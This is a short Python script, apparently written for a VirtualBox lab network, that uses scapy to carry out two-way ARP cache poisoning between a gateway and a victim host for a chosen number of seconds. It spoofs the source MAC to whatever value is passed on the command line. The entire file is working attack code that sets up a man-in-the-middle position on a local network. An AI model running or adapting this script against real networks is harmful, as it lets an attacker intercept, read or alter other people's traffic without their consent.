# usage: python3 randmac.py <seconds> <mac>   two-way ARP poisoning with a randomized source MAC
import sys, time
from scapy.all import Ether, ARP, sendp
IF, GW, VIC = "enp0s3", "10.10.10.1", "10.10.10.10"
GWM, VICM = "08:00:27:1c:5e:35", "08:00:27:15:c4:28"
dur, mac = float(sys.argv[1]), sys.argv[2]
end = time.time() + dur
while time.time() < end:
    sendp(Ether(src=mac, dst=VICM) / ARP(op=2, hwsrc=mac, psrc=GW, hwdst=VICM, pdst=VIC), iface=IF, verbose=0)
    sendp(Ether(src=mac, dst=GWM) / ARP(op=2, hwsrc=mac, psrc=VIC, hwdst=GWM, pdst=GW), iface=IF, verbose=0)
    time.sleep(1)
